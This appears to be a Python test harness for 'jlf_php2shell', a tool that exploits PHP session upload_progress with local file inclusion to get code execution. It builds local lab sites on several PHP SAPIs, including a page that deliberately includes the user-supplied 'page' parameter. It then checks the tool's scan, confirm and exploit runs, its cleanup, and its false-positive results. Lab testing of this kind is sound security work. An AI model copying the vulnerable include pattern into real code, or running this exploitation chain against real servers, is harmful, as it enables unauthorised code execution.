#!/usr/bin/env python3
"""Cross-SAPI real-world verification for jlf-php2shell (no mocks, real PHP SAPIs).

Runs the jlf_php2shell CLI against real PHP runtimes across as many SAPIs as are
available on the machine:
  - Apache HTTPD prefork with mod_php (apache2handler)
  - PHP-FPM pools (fpm-fcgi) via real cgi-fcgi FastCGI bridge to HTTP
  - PHP built-in server (cli-server) - optional baseline

For EACH SAPI it launches 4 isolated test configurations:
  A) Exploitable conditions: upload_progress=On, cleanup=Off, LFI page present, plus
     a fixed unpatched version banner (X-Powered-By: PHP/8.2.34 via auto_prepend_file)
     so CVE banner triage is deterministic on hosts whose PHP binary is already patched
  B) PHP default cleanup=On: NOT exploitable via Chain A (must report NOT_CONFIRMED)
  C) upload_progress=Off: session upload primitive disabled (must report NOT_CONFIRMED)
  D) Simulated patched version banner (X-Powered-By: PHP/8.2.35, expose_php=Off):
     scanner must report PATCHED

Verified with the real CLI:
  - Mixed-format bulk scan (bare IP:port + URL + IP:port) finds attack points and
    classifies A vs D accurately without sending OOM or PHP code
  - Bare IP:port auto confirm/exploit (no --lfi-url given) achieves RCE_CONFIRMED and
    executes real OS commands with output read back over HTTP
  - Automatic session cleanup removes payload files; remaining neutralized session
    entries contain ZERO "<?php" strings on disk (checked directly on filesystem)
  - Sites B and C produce ZERO false positives via confirm

Binary discovery: set env vars if binaries are not on standard PATH:
  JLF_PHP_BIN, JLF_APACHE_BIN, JLF_MOD_PHP_SO, JLF_FPM_BIN, JLF_CGI_FCGI_BIN
For non-root extracted Debian layouts, set JLF_BIN_ROOT=/path/to/usr and
JLF_LIB_PATH=/path/to/usr/lib/x86_64-linux-gnu.
"""
from __future__ import annotations

import glob
import http.client
import http.server
import json
import os
import pwd
import re
import shutil
import signal
import socket
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
from pathlib import Path

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO))

BIN_ROOT = os.environ.get("JLF_BIN_ROOT", "/usr")
LIB_PATH = os.environ.get("JLF_LIB_PATH", "")


def _find_bin(env_name: str, candidates: list[str]) -> str | None:
    v = os.environ.get(env_name)
    if v and Path(v).exists():
        return v
    for c in candidates:
        if Path(c).is_absolute():
            if "*" in c:
                hits = sorted(glob.glob(c))
                if hits:
                    return hits[-1]
            elif Path(c).exists():
                return c
        w = shutil.which(c)
        if w:
            return w
    return None


def _find_mod_php() -> str | None:
    v = os.environ.get("JLF_MOD_PHP_SO")
    if v and Path(v).exists():
        return v
    patterns = [
        str(Path(BIN_ROOT) / "lib/apache2/modules/libphp*.so"),
        "/usr/lib/apache2/modules/libphp*.so",
    ]
    for pat in patterns:
        hits = sorted(glob.glob(pat))
        if hits:
            return hits[-1]
    return None


def _free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def _write_webroot(path: Path) -> None:
    path.mkdir(parents=True, exist_ok=True)
    (path / "index.php").write_text(
        "<?php session_start(); header('Content-Type: text/html; charset=utf-8'); ?>"
        "<!doctype html><html><body><p>PHP <?php echo PHP_VERSION; ?> (<?php echo php_sapi_name(); ?>)</p>"
        "<a href=\"/view.php?page=welcome\">View</a><a href=\"/plain_upload.php\">Plain</a>"
        "</body></html>",
        encoding="ascii")
    (path / "view.php").write_text(
        "<?php $p = isset($_GET['page']) ? $_GET['page'] : ''; if ($p !== '') { include($p); } echo \"\\nVIEW_END\\n\";",
        encoding="ascii")
    (path / "view_sess.php").write_text(
        "<?php session_start(); $p = isset($_GET['page']) ? $_GET['page'] : ''; if ($p !== '') { include($p); } echo \"\\nVIEW_SESS_END\\n\";",
        encoding="ascii")
    (path / "plain_upload.php").write_text(
        "<?php header('Content-Type: text/plain'); echo \"PLAIN_NO_SESSION_START\\n\";",
        encoding="ascii")
    (path / "patched_index.php").write_text(
        "<?php header('X-Powered-By: PHP/8.2.35'); session_start(); echo \"patched header check OK\";",
        encoding="ascii")


class FCGIBridge(http.server.ThreadingHTTPServer):
    daemon_threads = True

    def __init__(self, addr, docroot: Path, fcgi_port: int, cgi_fcgi_bin: str):
        self.docroot = str(docroot.resolve())
        self.fcgi_port = fcgi_port
        self.cgi_fcgi_bin = cgi_fcgi_bin
        super().__init__(addr, _BridgeHandler)


class _BridgeHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def _handle(self):
        srv: FCGIBridge = self.server  # type: ignore[assignment]
        sp = urllib.parse.urlsplit(self.path)
        path = sp.path or "/"
        if path.endswith("/"):
            path = path + "index.php"
        local_fs = os.path.join(srv.docroot, path.lstrip("/"))
        if not path.endswith(".php") or not os.path.exists(local_fs):
            if path in ("/robots.txt",) and os.path.exists(local_fs):
                data = Path(local_fs).read_bytes()
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)
            else:
                data = b"404 Not Found (bridge)"
                self.send_response(404)
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)
            return

        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length) if length else b""
        env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "LD_LIBRARY_PATH": LIB_PATH,
            "GATEWAY_INTERFACE": "CGI/1.1",
            "SERVER_PROTOCOL": "HTTP/1.1",
            "REQUEST_METHOD": self.command,
            "REQUEST_URI": self.path,
            "QUERY_STRING": sp.query,
            "SCRIPT_FILENAME": local_fs,
            "SCRIPT_NAME": path,
            "DOCUMENT_ROOT": srv.docroot,
            "SERVER_NAME": "127.0.0.1",
            "SERVER_ADDR": "127.0.0.1",
            "SERVER_PORT": str(self.server.server_address[1]),  # type: ignore[attr-defined]
            "REMOTE_ADDR": "127.0.0.1",
            "REMOTE_PORT": "54321",
            "REDIRECT_STATUS": "200",
        }
        ct = self.headers.get("Content-Type")
        if ct:
            env["CONTENT_TYPE"] = ct
        if body:
            env["CONTENT_LENGTH"] = str(len(body))
        for k, v in self.headers.items():
            kl = k.lower()
            if kl in ("host", "connection", "content-length", "content-type", "accept-encoding"):
                continue
            env["HTTP_" + k.upper().replace("-", "_")] = v

        try:
            r = subprocess.run(
                [srv.cgi_fcgi_bin, "-bind", "-connect", f"127.0.0.1:{srv.fcgi_port}"],
                input=body, env=env, capture_output=True, timeout=30)
            out = r.stdout
        except Exception as exc:
            data = f"Bridge error: {exc}".encode()
            self.send_response(502)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)
            return

        idx, sep = out.find(b"\r\n\r\n"), 4
        if idx == -1:
            idx, sep = out.find(b"\n\n"), 2
        raw_h = out[:idx].decode("latin-1", "replace") if idx != -1 else ""
        body_out = out[idx + sep:] if idx != -1 else out
        status = 200
        hdr_pairs: list[tuple[str, str]] = []
        for line in raw_h.replace("\r\n", "\n").split("\n"):
            if ":" not in line:
                continue
            k, v = line.split(":", 1)
            k, v = k.strip(), v.strip()
            if k.lower() == "status":
                try:
                    status = int(v.split()[0])
                except ValueError:
                    pass
            elif k.lower() not in ("content-length", "connection", "transfer-encoding"):
                hdr_pairs.append((k, v))
        self.send_response(status)
        for k, v in hdr_pairs:
            self.send_header(k, v)
        self.send_header("Content-Length", str(len(body_out)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.write(body_out)

    do_GET = _handle
    do_POST = _handle


def _stop_group(proc: subprocess.Popen | None, extra_procs: list | None = None) -> None:
    for p in (extra_procs or []):
        try:
            if p.poll() is None:
                p.terminate()
                p.wait(timeout=3)
        except Exception:
            try:
                p.kill()
            except Exception:
                pass
    if proc is not None:
        try:
            if proc.poll() is None:
                os.killpg(proc.pid, signal.SIGTERM)
                proc.wait(timeout=5)
        except Exception:
            try:
                os.killpg(proc.pid, signal.SIGKILL)
            except Exception:
                pass


class Site:
    def __init__(self, name: str, http_port: int, sess_dir: Path, sapi: str):
        self.name = name
        self.http_port = http_port
        self.sess_dir = sess_dir
        self.sapi = sapi
        self.url = f"http://127.0.0.1:{http_port}"
        self.proc: subprocess.Popen | None = None
        self.fpm_port: int | None = None
        self.bridge: FCGIBridge | None = None


def launch_sapi_stack(sapi: str, root_dir: Path) -> tuple[list[Site], list, Path]:
    """Launch sites A/B/C/D on the chosen SAPI. Returns (sites, cleanup_fn_args, log_dir)."""
    web_root = root_dir / "webroot"
    _write_webroot(web_root)
    # Separate clean docroot for patched header site (avoid links to non-patched pages)
    web_patched = root_dir / "web_patched"
    web_patched.mkdir(parents=True, exist_ok=True)
    shutil.copy(web_root / "patched_index.php", web_patched / "patched_index.php")
    (web_patched / "index.php").write_text(
        "<?php header('X-Powered-By: PHP/8.2.35'); session_start(); echo 'PATCHED SITE OK';",
        encoding="ascii")

    # Outside all webroots so it is never served directly; runs before each PHP script on A.
    unpat_prepend = root_dir / "unpatched_banner_prepend.php"
    unpat_prepend.write_text(
        "<?php header_remove('X-Powered-By'); header('X-Powered-By: PHP/8.2.34');\n",
        encoding="ascii")

    specs = [
        ("A_exploitable", web_root, 1, 0, False),   # cleanup Off
        ("B_cleanup_on", web_root, 1, 1, False),    # cleanup On (PHP default)
        ("C_up_disabled", web_root, 0, 0, False),   # upload_progress Off
        ("D_patched_hdr", web_patched, 1, 0, True), # expose_php Off + simulated 8.2.35 header
    ]
    sites: list[Site] = []
    procs: list = []
    fpm_pools: list[tuple[Site, int, Path]] = []

    if sapi == "php-fpm":
        php_fpm = _find_bin("JLF_FPM_BIN", [
            str(Path(BIN_ROOT) / "sbin/php-fpm8.2"),
            str(Path(BIN_ROOT) / "sbin/php-fpm*"),
            "php-fpm", "php-fpm8.5", "php-fpm8.4", "php-fpm8.3", "php-fpm8.2", "php-fpm8.1"])
        cgi_fcgi = _find_bin("JLF_CGI_FCGI_BIN", [str(Path(BIN_ROOT) / "bin/cgi-fcgi"), "cgi-fcgi"])
        if not php_fpm or not cgi_fcgi:
            raise RuntimeError("php-fpm or cgi-fcgi binary not found")
        fpm_run = root_dir / "fpm"
        fpm_run.mkdir(parents=True, exist_ok=True)
        blocks = [
            f"pid = {fpm_run}/fpm.pid\n",
            f"error_log = {fpm_run}/fpm_err.log\n",
            "daemonize = no\nlog_level = warning\n",
        ]
        for name, docroot, up, cl, exp_off in specs:
            s = Site(name, _free_port(), root_dir / f"sess_{name}", sapi)
            s.sess_dir.mkdir(parents=True)
            fcgi_p = _free_port()
            s.fpgi_port = fcgi_p  # type: ignore[attr-defined]
            pool_name = name.lower()
            ug_lines = (f"user = {pwd.getpwuid(os.getuid()).pw_name}\n"
                        f"group = {pwd.getpwgrp(os.getgid()).gr_name}\n") if os.getuid() == 0 else ""
            prepend_fpm = (f"php_admin_value[auto_prepend_file] = {unpat_prepend}\n"
                           if name == "A_exploitable" else "")
            blocks.append(f"""
[{pool_name}]
{ug_lines}listen = 127.0.0.1:{fcgi_p}
pm = static
pm.max_children = 3
catch_workers_output = yes
php_admin_value[session.save_path] = {s.sess_dir}
php_admin_flag[session.upload_progress.enabled] = {'1' if up else '0'}
php_admin_flag[session.upload_progress.cleanup] = {'1' if cl else '0'}
php_admin_flag[expose_php] = {'0' if exp_off else '1'}
php_admin_value[display_errors] = 1
php_admin_value[error_reporting] = 32767
{prepend_fpm}""")
            bridge = FCGIBridge(("127.0.0.1", s.http_port), docroot, fcgi_p, cgi_fcgi)
            t = threading.Thread(target=bridge.serve_forever, daemon=True)
            t.start()
            s.bridge = bridge
            sites.append(s)
            fpm_pools.append((s, fcgi_p, docroot))

        conf = fpm_run / "pools.conf"
        conf.write_text("".join(blocks), encoding="ascii")
        proc = subprocess.Popen([php_fpm, "-F", "-y", str(conf)], cwd=str(fpm_run),
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                start_new_session=True)
        procs.append(proc)
        time.sleep(1.5)
        # Give PHP-FPM explicit session save_path for all pools via user_ini? Verify with probe below.
        return sites, (proc, procs, sites), fpm_run

    if sapi == "apache-mod_php":
        apache_bin = _find_bin("JLF_APACHE_BIN", [str(Path(BIN_ROOT) / "sbin/apache2"), "apache2", "httpd"])
        mod_php = _find_mod_php()
        if not apache_bin or not mod_php:
            raise RuntimeError("Apache httpd binary or mod_php .so not found")
        mods_dir = str(Path(mod_php).parent)
        for name, docroot, up, cl, exp_off in specs:
            s = Site(name, _free_port(), root_dir / f"sess_{name}", sapi)
            s.sess_dir.mkdir(parents=True)
            sdir_root = root_dir / f"apache_{name}"
            sdir_root.mkdir(parents=True, exist_ok=True)
            prepend_apache = (f'  php_admin_value auto_prepend_file "{unpat_prepend}"\n'
                              if name == "A_exploitable" else "")
            aconf = f"""
ServerRoot "{BIN_ROOT}"
DefaultRuntimeDir "{sdir_root}"
PidFile "{sdir_root}/httpd.pid"
ServerName 127.0.0.1
Listen 127.0.0.1:{s.http_port}
ErrorLog "{sdir_root}/error.log"
LogLevel warn
LoadModule mpm_prefork_module {mods_dir}/mod_mpm_prefork.so
LoadModule authz_core_module {mods_dir}/mod_authz_core.so
LoadModule dir_module {mods_dir}/mod_dir.so
LoadModule php_module {mod_php}
DirectoryIndex index.php
DefaultType text/html
StartServers 2
MinSpareServers 2
MaxSpareServers 3
MaxRequestWorkers 4
ServerLimit 4
DocumentRoot "{docroot}"
<Directory "{docroot}">
  AllowOverride None
  Require all granted
</Directory>
<FilesMatch "\\.php$">
  SetHandler application/x-httpd-php
</FilesMatch>
<IfModule php_module>
  php_admin_value session.save_path "{s.sess_dir}"
  php_admin_flag session.upload_progress.enabled {'on' if up else 'off'}
  php_admin_flag session.upload_progress.cleanup {'on' if cl else 'off'}
  php_admin_flag expose_php {'off' if exp_off else 'on'}
  php_admin_value display_errors 1
{prepend_apache}</IfModule>
"""
            cf = sdir_root / "httpd.conf"
            cf.write_text(aconf, encoding="ascii")
            p = subprocess.Popen([apache_bin, "-d", BIN_ROOT, "-f", str(cf), "-D", "FOREGROUND"],
                                 cwd=str(sdir_root), stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                 start_new_session=True)
            s.proc = p
            procs.append(p)
            sites.append(s)
        time.sleep(2.0)
        return sites, (None, procs, sites), root_dir

    if sapi == "cli-server":
        php_cli = _find_bin("JLF_PHP_BIN", [str(Path(BIN_ROOT) / "bin/php8.2"), "php", "php8.2"])
        if not php_cli:
            raise RuntimeError("php CLI binary not found")
        for name, docroot, up, cl, exp_off in specs:
            s = Site(name, _free_port(), root_dir / f"sess_{name}", sapi)
            s.sess_dir.mkdir(parents=True)
            args = [php_cli]
            if name == "A_exploitable":
                args += ["-d", f"auto_prepend_file={unpat_prepend}"]
            args += [
                    "-d", f"session.save_path={s.sess_dir}",
                    "-d", f"session.upload_progress.enabled={'1' if up else '0'}",
                    "-d", f"session.upload_progress.cleanup={'1' if cl else '0'}",
                    "-d", f"expose_php={'0' if exp_off else '1'}",
                    "-d", "display_errors=1", "-d", "log_errors=0",
                    "-S", f"127.0.0.1:{s.http_port}", "-t", str(docroot)]
            p = subprocess.Popen(args, cwd=str(root_dir), stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                 start_new_session=True)
            s.proc = p
            procs.append(p)
            sites.append(s)
        time.sleep(1.5)
        return sites, (None, procs, sites), root_dir

    raise ValueError(f"Unknown SAPI {sapi}")


def teardown_stack(procs: list, sites: list[Site]) -> None:
    for s in sites:
        if s.bridge is not None:
            try:
                s.bridge.shutdown()
                s.bridge.server_close()
            except Exception:
                pass
    for p in procs:
        try:
            if p.poll() is None:
                os.killpg(p.pid, signal.SIGTERM)
                p.wait(timeout=5)
        except Exception:
            try:
                os.killpg(p.pid, signal.SIGKILL)
            except Exception:
                pass


def run_cli(cfg_dir: Path, args: list[str], env_extra: dict[str, str] | None = None) -> subprocess.CompletedProcess:
    cfg_dir.mkdir(parents=True, exist_ok=True)
    env = dict(os.environ, PYTHONPATH=str(REPO), JLF_CONFIG_DIR=str(cfg_dir))
    if LIB_PATH:
        env["LD_LIBRARY_PATH"] = LIB_PATH + (":" + env["LD_LIBRARY_PATH"] if env.get("LD_LIBRARY_PATH") else "")
    if env_extra:
        env.update(env_extra)
    return subprocess.run([sys.executable, "-m", "jlf_php2shell"] + args,
                          cwd=str(REPO), env=env, capture_output=True, text=True, timeout=150)


def verify_sapi(sapi: str, work_root: Path) -> dict:
    tmp = work_root / sapi.replace("/", "_").replace(" ", "_")
    tmp.mkdir(parents=True, exist_ok=True)
    sites, teardown_info, log_dir = launch_sapi_stack(sapi, tmp)
    by_name = {s.name: s for s in sites}
    a, b, c, d = by_name["A_exploitable"], by_name["B_cleanup_on"], by_name["C_up_disabled"], by_name["D_patched_hdr"]
    results: dict = {"sapi": sapi, "checks": []}

    def rec(name: str, ok: bool, detail: str) -> None:
        results["checks"].append({"name": name, "passed": bool(ok), "detail": detail})
        print(f"  [{'PASS' if ok else 'FAIL'}] [{sapi}] {name} - {detail}", flush=True)

    cfg = tmp / "consent"
    try:
        # Health check: verify each site's PHP info before testing
        for s in (a, b, c):
            c_http = http.client.HTTPConnection("127.0.0.1", s.http_port, timeout=8)
            c_http.request("GET", "/index.php")
            r = c_http.getresponse(); body = r.read().decode("latin1", "replace"); c_http.close()
            s.ver_info = body  # type: ignore[attr-defined]
        m_runtime = re.search(r"PHP ([0-9.]+) \(([^)]+)\)", getattr(a, "ver_info", ""))
        results["runtime_banner"] = (f"PHP {m_runtime.group(1)} SAPI={m_runtime.group(2)}" if m_runtime else "unknown")
        print(f"  runtime banner: {results['runtime_banner']}", flush=True)

        # 1. Mixed bulk CLI scan (bare IP:port for A, URL for D patched_header, bare IP:port for C)
        tfile = tmp / "targets.txt"
        d_url = f"{d.url}/patched_index.php"
        tfile.write_text(f"# mixed targets\n127.0.0.1:{a.http_port}\n{d_url}\n127.0.0.1:{c.http_port}\n", encoding="ascii")
        json_out = tmp / "scan.json"
        html_out = tmp / "scan.html"
        p_scan = run_cli(cfg, ["scan", "-f", str(tfile), "--allow-private", "--threads", "3",
                               "--yes", "--json", "--json-out", str(json_out), "--html-out", str(html_out),
                               "--db", str(tmp / "scan.db")])
        scan_data = json.loads(json_out.read_text(encoding="utf-8")) if json_out.exists() else {}
        rs = scan_data.get("results", [])
        r_a = rs[0] if len(rs) > 0 else {}
        r_d = rs[1] if len(rs) > 1 else {}
        r_c = rs[2] if len(rs) > 2 else {}
        surf_a = r_a.get("attack_surface") or {}
        has_lfi = any("view.php?page=" in t for t in (surf_a.get("lfi_candidates") or []))
        rec("Bulk mixed IP:port + URL scan classifies vulnerable vs patched and finds LFI attack points",
            p_scan.returncode == 0 and r_a.get("cve_verdict") == "VULNERABLE" and has_lfi
            and r_d.get("cve_verdict") == "PATCHED" and r_a.get("max_request_body_bytes", 999999) < 4096
            and (r_c.get("primitives") or {}).get("session_fixation_post_body") is False,
            f"rc={p_scan.returncode}, A={r_a.get('cve_verdict')} (LFI cands={len(surf_a.get('lfi_candidates') or [])}), D={r_d.get('cve_verdict')}, C fixation_via_upload_progress={ (r_c.get('primitives') or {}).get('session_fixation_post_body') }")

        # 2. Zero-hint CLI confirm with ONLY bare IP:port on A using default /tmp? A has custom sess_dir -> pass --session-dir
        # (3a) With explicit session-dir override on custom dir (realistic custom pool path)
        p_conf = run_cli(cfg, ["confirm", "-u", f"127.0.0.1:{a.http_port}", "--allow-private",
                               "--session-dir", str(a.sess_dir), "--json"])
        conf_j = json.loads(p_conf.stdout) if p_conf.returncode in (0, 1) else {}
        conf_res = (conf_j.get("results") or [{}])[0]
        rec("CLI confirm on custom session path achieves RCE_CONFIRMED without OS command and cleans up",
            p_conf.returncode == 0 and conf_res.get("rce_confirmed") is True
            and conf_res.get("os_shell_command_executed") is False and conf_res.get("cleanup", {}).get("verified_removed") is True,
            f"rc={p_conf.returncode}, verdict={conf_res.get('verdict')}, upload={conf_res.get('upload_endpoint')}, attempts={conf_res.get('attempts')}")

        # (3b) Real OS command execution via exploit CLI with default auto-discovery on custom session path
        marker_cmd = "printf 'JLF_%s_%s' $((20+5)) $(uname -s)"
        p_exp = run_cli(cfg, ["exploit", "--chain", "session-lfi", "-u", f"127.0.0.1:{a.http_port}", "--allow-private",
                              "--session-dir", str(a.sess_dir), "-c", marker_cmd,
                              "--json", "--html-out", str(tmp / "exploit.html")])
        exp_j = json.loads(p_exp.stdout) if p_exp.returncode in (0, 1) else {}
        exp_res = (exp_j.get("results") or [{}])[0]
        proof = exp_res.get("proof", "")
        sess_php_leftover = []
        for f in a.sess_dir.glob("sess_*"):
            try:
                if b"<?php" in f.read_bytes():
                    sess_php_leftover.append(f.name)
            except OSError:
                pass
        rec("CLI exploit executes real OS command (shell arithmetic + uname) and leaves ZERO PHP code in session dir",
            p_exp.returncode == 0 and exp_res.get("rce_confirmed") is True
            and "JLF_25_Linux" in proof and not sess_php_leftover,
            f"proof={proof!r}, leftover_php_session_files={len(sess_php_leftover)}, cleanup_verified={exp_res.get('cleanup', {}).get('verified_removed')}")

        # (3c) Non-session writer (plain_upload.php has NO session_start / NO Set-Cookie)
        plain_writer = f"{a.url}/plain_upload.php"
        p_ns = run_cli(cfg, ["confirm", "-u", a.url, "--upload-url", plain_writer,
                             "--session-dir", str(a.sess_dir),
                             "--lfi-url", f"{a.url}/view.php?page={{path}}", "--allow-private", "--json"])
        ns_j = json.loads(p_ns.stdout) if p_ns.stdout.strip().startswith("{") else {}
        ns_res = (ns_j.get("results") or [{}])[0]
        rec("Non-session writer script (no session_start, no Set-Cookie) exploited via upload_progress",
            p_ns.returncode == 0 and ns_res.get("rce_confirmed") is True and ns_res.get("upload_endpoint") == plain_writer,
            f"upload_endpoint={ns_res.get('upload_endpoint')}, rce={ns_res.get('rce_confirmed')}")

        # 4. False-positive checks: B (cleanup=On) and C (upload_progress=Off) must NOT confirm
        for label, site in (("B (cleanup=On default)", b), ("C (upload_progress=Off)", c)):
            p_neg = run_cli(cfg, ["confirm", "-u", f"127.0.0.1:{site.http_port}", "--allow-private",
                                  "--session-dir", str(site.sess_dir), "--lfi-url", f"{site.url}/view.php?page={{path}}",
                                  "--json"])
            neg_j = json.loads(p_neg.stdout) if p_neg.stdout.strip().startswith("{") else {}
            neg_res = (neg_j.get("results") or [{}])[0]
            php_left = 0
            for f in site.sess_dir.glob("sess_*"):
                try:
                    if b"<?php" in f.read_bytes():
                        php_left += 1
                except OSError:
                    pass
            rec(f"Zero false positives on {label}: reports NOT_CONFIRMED and neutralizes all attempted session code",
                p_neg.returncode == 1 and neg_res.get("rce_confirmed") is False and php_left == 0,
                f"rc={p_neg.returncode}, status={neg_res.get('status')}, neutralized={neg_res.get('cleanup', {}).get('neutralized_attempt_sessions')}, leftover_php={php_left}")

        results["passed"] = sum(1 for c in results["checks"] if c["passed"])
        results["total"] = len(results["checks"])
    finally:
        teardown_stack(teardown_info[1], sites)
    return results


def main() -> int:
    work_root = Path(tempfile.mkdtemp(prefix="jlf_cross_sapi_"))
    candidates = ["apache-mod_php", "php-fpm", "cli-server"]
    selected = sys.argv[1:] if len(sys.argv) > 1 else candidates
    all_results: list[dict] = []
    try:
        for sapi in selected:
            if sapi not in candidates:
                print(f"Unknown SAPI key {sapi}; choose from {candidates}")
                return 2
            print(f"\n================ SAPI: {sapi} ================", flush=True)
            try:
                r = verify_sapi(sapi, work_root)
                all_results.append(r)
                print(f"SAPI {sapi} summary: {r['passed']}/{r['total']} passed", flush=True)
            except Exception as exc:
                print(f"[SKIP/ERROR] SAPI {sapi} could not be launched or failed: {type(exc).__name__}: {exc}", flush=True)
                all_results.append({"sapi": sapi, "skipped": True, "error": f"{type(exc).__name__}: {exc}", "checks": []})
    finally:
        shutil.rmtree(work_root, ignore_errors=True)

    print("\n================ CROSS-SAPI MATRIX SUMMARY ================")
    total_pass, total_checks, sapis_passed = 0, 0, 0
    for r in all_results:
        if r.get("skipped"):
            print(f"{r['sapi']:16s}: SKIPPED ({r['error']})")
            continue
        total_pass += r["passed"]
        total_checks += r["total"]
        if r["passed"] == r["total"]:
            sapis_passed += 1
        print(f"{r['sapi']:16s}: {r['passed']}/{r['total']} PASSED")
    print(f"TOTAL: {total_pass}/{total_checks} checks passed across {sapis_passed} SAPI environments.")
    return 0 if total_checks > 0 and total_pass == total_checks and sapis_passed > 0 else 1


if __name__ == "__main__":
    raise SystemExit(main())
